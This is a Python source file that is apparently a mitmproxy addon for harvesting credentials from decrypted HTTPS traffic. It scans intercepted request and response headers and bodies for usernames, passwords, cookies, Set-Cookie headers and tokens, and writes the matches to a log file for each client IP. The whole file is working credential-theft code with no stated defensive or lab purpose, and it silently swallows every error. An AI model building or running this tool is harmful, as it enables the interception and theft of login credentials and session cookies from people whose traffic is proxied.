"""
mitmproxy addon to capture credentials from decrypted HTTPS traffic.
Use with: mitmdump -s mitm_addon.py ...
Writes to Captures/<client_ip>_mitm/leaks.log (CAPTURES_DIR from env).
Saves in readable text (decodes URL-encoding).
Deduplicates by host: one credentials per host, one cookie/set_cookie per host per cookie name.
"""
import hashlib
import os
import re
import sys
from urllib.parse import unquote, urlparse

# Load patterns from the same directory as this addon
_sys_path_0 = os.path.dirname(os.path.abspath(__file__))
if _sys_path_0 not in sys.path:
    sys.path.insert(0, _sys_path_0)
from common import CREDENTIAL_PATTERNS

CAPTURES_DIR = os.environ.get("CAPTURES_DIR", "Captures")

# Per-client cache of (host, kind, detail_key) already written to avoid duplicates
_seen: dict[str, set[tuple[str, str, str]]] = {}


def _host_from_url(source_url: str) -> str:
    """Return host (domain) from URL, normalised (no path, lowercase)."""
    if not source_url or not source_url.strip():
        return ""
    try:
        parsed = urlparse(source_url if "://" in source_url else "https://" + source_url)
        netloc = (parsed.netloc or "").lower()
        return netloc.split(":")[0] or ""
    except Exception:
        return ""


def _cookie_name_from_match(match: str, kind: str) -> str:
    """Extract cookie name from 'Cookie: name=val' or 'Set-Cookie: name=val; ...' for dedup key."""
    try:
        if kind == "cookie" and ":" in match:
            rest = match.split(":", 1)[1].strip()
        elif kind == "set_cookie" and ":" in match:
            rest = match.split(":", 1)[1].strip()
        else:
            rest = match
        part = rest.split(";")[0].strip()
        if "=" in part:
            return part.split("=", 1)[0].strip()
    except Exception:
        pass
    return hashlib.md5(match.encode("utf-8", errors="replace")).hexdigest()[:16]


def _detail_key(kind: str, match: str) -> str:
    """Unique key for this leak for dedup: per-host for credentials, per-host per cookie name for cookies."""
    if kind == "credentials":
        return "credentials"
    if kind in ("cookie", "set_cookie"):
        return _cookie_name_from_match(match, kind)
    return hashlib.md5(match.encode("utf-8", errors="replace")).hexdigest()[:24]


def _load_seen(client_id: str) -> set[tuple[str, str, str]]:
    """Load (host, kind, detail_key) from existing leaks.log for this client."""
    seen: set[tuple[str, str, str]] = set()
    root = os.path.join(CAPTURES_DIR, client_id)
    path = os.path.join(root, "leaks.log")
    if not os.path.isfile(path):
        return seen
    try:
        with open(path, "r", encoding="utf-8", errors="replace") as f:
            for line in f:
                line = line.rstrip("\n")
                if " | source_url=" not in line:
                    continue
                left, url_part = line.split(" | source_url=", 1)
                url = url_part.strip()
                host = _host_from_url(url)
                m = re.match(r"\[([^\]]+)\]\s*(.*)", left.strip())
                if not m:
                    continue
                kind_existing, match_existing = m.group(1), m.group(2).strip()
                detail = _detail_key(kind_existing, match_existing)
                seen.add((host, kind_existing, detail))
    except Exception:
        pass
    return seen


def _already_seen(client_id: str, host: str, kind: str, match: str) -> bool:
    if not host:
        return False
    if client_id not in _seen:
        _seen[client_id] = _load_seen(client_id)
    detail = _detail_key(kind, match)
    return (host, kind, detail) in _seen[client_id]


def _mark_seen(client_id: str, host: str, kind: str, match: str) -> None:
    if not host:
        return
    if client_id not in _seen:
        _seen[client_id] = _load_seen(client_id)
    detail = _detail_key(kind, match)
    _seen[client_id].add((host, kind, detail))


def _client_id(flow) -> str:
    try:
        addr = flow.client_conn.peername
        if addr:
            return f"{addr[0]}_mitm"
    except Exception:
        pass
    return "unknown_mitm"


def _request_url(flow) -> str:
    """Build full request URL (scheme://host:port/path) for logging."""
    try:
        if hasattr(flow.request, "pretty_url") and flow.request.pretty_url:
            return flow.request.pretty_url
        scheme = getattr(flow.request, "scheme", "https") or "https"
        host = flow.request.host or ""
        if isinstance(host, bytes):
            host = host.decode("utf-8", errors="replace")
        port = getattr(flow.request, "port", None) or (443 if scheme == "https" else 80)
        path = flow.request.path or "/"
        if isinstance(path, bytes):
            path = path.decode("utf-8", errors="replace")
        if not path.startswith("/"):
            path = "/" + path
        if (scheme == "https" and port == 443) or (scheme == "http" and port == 80):
            return f"{scheme}://{host}{path}"
        return f"{scheme}://{host}:{port}{path}"
    except Exception:
        return ""


def _log_leak(client_id: str, kind: str, match: str, source_url: str = "") -> None:
    host = _host_from_url(source_url)
    if host and _already_seen(client_id, host, kind, match):
        return
    root = os.path.join(CAPTURES_DIR, client_id)
    os.makedirs(root, exist_ok=True)
    path = os.path.join(root, "leaks.log")
    line = f"[{kind}] {match}"
    if source_url:
        line += f" | source_url={source_url[:500]}"
    line += "\n"
    try:
        with open(path, "a") as f:
            f.write(line)
        _mark_seen(client_id, host, kind, match)
    except Exception:
        pass


def request(flow):
    try:
        client_id = _client_id(flow)
        source_url = _request_url(flow)

        # Build text from headers (Cookie, Authorization, etc.) and body
        header_lines = []
        for name, value in (flow.request.headers.items() if hasattr(flow.request.headers, "items") else (flow.request.headers or [])):
            n = name.decode("utf-8", errors="replace") if isinstance(name, bytes) else name
            v = value.decode("utf-8", errors="replace") if isinstance(value, bytes) else value
            header_lines.append(f"{n}: {v}")
        headers_text = "\n".join(header_lines)

        body = flow.request.content or b""
        try:
            body_text = body.decode("utf-8", errors="ignore")
        except Exception:
            body_text = body.decode("latin-1", errors="ignore")
        ct = flow.request.headers.get("content-type") or ""
        if isinstance(ct, bytes):
            ct = ct.decode("utf-8", errors="replace")
        content_type = ct.lower()
        if "application/x-www-form-urlencoded" in content_type or "urlencoded" in content_type or re.search(r"%[0-9a-fA-F]{2}", body_text):
            body_text = unquote(body_text)
        text = headers_text + "\n\n" + body_text if headers_text else body_text
        if not text.strip():
            return

        cred_matches = {}
        for pat, kind in CREDENTIAL_PATTERNS:
            try:
                for m in re.finditer(pat, text):
                    if kind not in cred_matches:
                        cred_matches[kind] = m.group(0)
            except Exception:
                pass
        user_match = cred_matches.get("user")
        pass_match = cred_matches.get("password")
        if user_match and pass_match:
            _log_leak(client_id, "credentials", f"[user] {user_match} | [password] {pass_match}", source_url)
        else:
            for kind, match in cred_matches.items():
                _log_leak(client_id, kind, match, source_url)
    except Exception:
        pass


def response(flow):
    """Capture Set-Cookie from response headers and JWT/tokens from response body."""
    try:
        client_id = _client_id(flow)
        source_url = _request_url(flow)
        header_lines = []
        for name, value in (flow.response.headers.items() if hasattr(flow.response.headers, "items") else (flow.response.headers or [])):
            n = name.decode("utf-8", errors="replace") if isinstance(name, bytes) else name
            v = value.decode("utf-8", errors="replace") if isinstance(value, bytes) else value
            header_lines.append(f"{n}: {v}")
        headers_text = "\n".join(header_lines)
        for pat, kind in CREDENTIAL_PATTERNS:
            if kind != "set_cookie":
                continue
            try:
                for m in re.finditer(pat, headers_text):
                    _log_leak(client_id, kind, m.group(0), source_url)
            except Exception:
                pass
        body = flow.response.content or b""
        if body:
            try:
                body_text = body.decode("utf-8", errors="ignore")
            except Exception:
                body_text = body.decode("latin-1", errors="ignore")
            for pat, kind in CREDENTIAL_PATTERNS:
                if kind in ("set_cookie", "cookie", "user", "password"):
                    continue
                try:
                    for m in re.finditer(pat, body_text):
                        _log_leak(client_id, kind, m.group(0), source_url)
                except Exception:
                    pass
    except Exception:
        pass
